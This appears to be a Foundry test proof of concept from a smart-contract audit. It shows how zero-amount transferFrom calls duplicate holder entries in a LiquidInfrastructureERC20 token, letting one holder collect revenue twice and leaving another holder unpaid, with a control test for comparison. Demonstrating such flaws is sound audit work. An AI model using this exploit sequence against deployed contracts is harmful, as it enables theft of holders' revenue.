// SPDX-License-Identifier: Apache-2.0
pragma solidity 0.8.12;

import "forge-std/Test.sol";
import "contracts/LiquidInfrastructureERC20.sol";
import "contracts/TestERC20A.sol";

contract H1InvariantL01Test is Test {
    LiquidInfrastructureERC20 internal erc;
    TestERC20A internal revenue;

    address internal alice = makeAddr("alice"); // funded approved holder
    address internal bob = makeAddr("bob"); // attacker's zero-balance approved account
    address internal carol = makeAddr("carol"); // later honest holder, the victim
    address internal attacker = makeAddr("attacker");
    address internal zeroSource = makeAddr("zeroSource");

    uint256 internal constant PERIOD = 5;

    function setUp() public {
        revenue = new TestERC20A();

        address[] memory managed = new address[](0);
        address[] memory approved = new address[](3);
        approved[0] = alice;
        approved[1] = bob;
        approved[2] = carol;
        address[] memory distributable = new address[](1);
        distributable[0] = address(revenue);

        erc = new LiquidInfrastructureERC20(
            "Liquid Infrastructure",
            "LIQ",
            managed,
            approved,
            PERIOD,
            distributable
        );

        erc.mint(alice, 100);
    }

    function _fundEpoch() internal {
        revenue.transfer(address(erc), 200);
        vm.roll(erc.LastDistribution() + PERIOD);
    }

    function test_H1InvariantL01_PermissionlessZeroTransferFromDuplicatesHolderAndStealsRevenue() public {
        // A zero amount passes the allowance check even with no allowance. Bob stays at zero,
        // so each call appends another holder entry without changing his balance.
        vm.startPrank(attacker);
        erc.transferFrom(zeroSource, bob, 0);
        erc.transferFrom(zeroSource, bob, 0);
        vm.stopPrank();

        // The first funded receipt appends one more entry; alice is removed on exit.
        vm.prank(alice);
        erc.transfer(bob, 100);

        erc.mint(carol, 100);
        _fundEpoch();

        // Bob collects twice against one 100-share balance, leaving the epoch short.
        erc.distribute(2);
        assertTrue(erc.LockedForDistribution(), "epoch still has unpaid entries");

        (bool ok, ) = address(erc).call(
            abi.encodeWithSelector(erc.distribute.selector, 2)
        );
        assertFalse(ok, "later batch reverts after duplicate payouts exhaust revenue");

        assertEq(revenue.balanceOf(bob), 200, "duplicate entries multiply bob payout");
        assertEq(revenue.balanceOf(carol), 0, "carol loses her entire equal share");
        assertEq(revenue.balanceOf(alice), 0, "alice exited before the epoch");
    }

    function test_H1InvariantL01_Control_SingleEntryPaidOnce() public {
        vm.prank(alice);
        erc.transfer(bob, 100);

        erc.mint(carol, 100);
        _fundEpoch();

        erc.distributeToAllHolders();

        assertEq(revenue.balanceOf(bob), 100, "one holder entry is paid once");
        assertEq(revenue.balanceOf(carol), 100, "later holder keeps her share");
    }
}
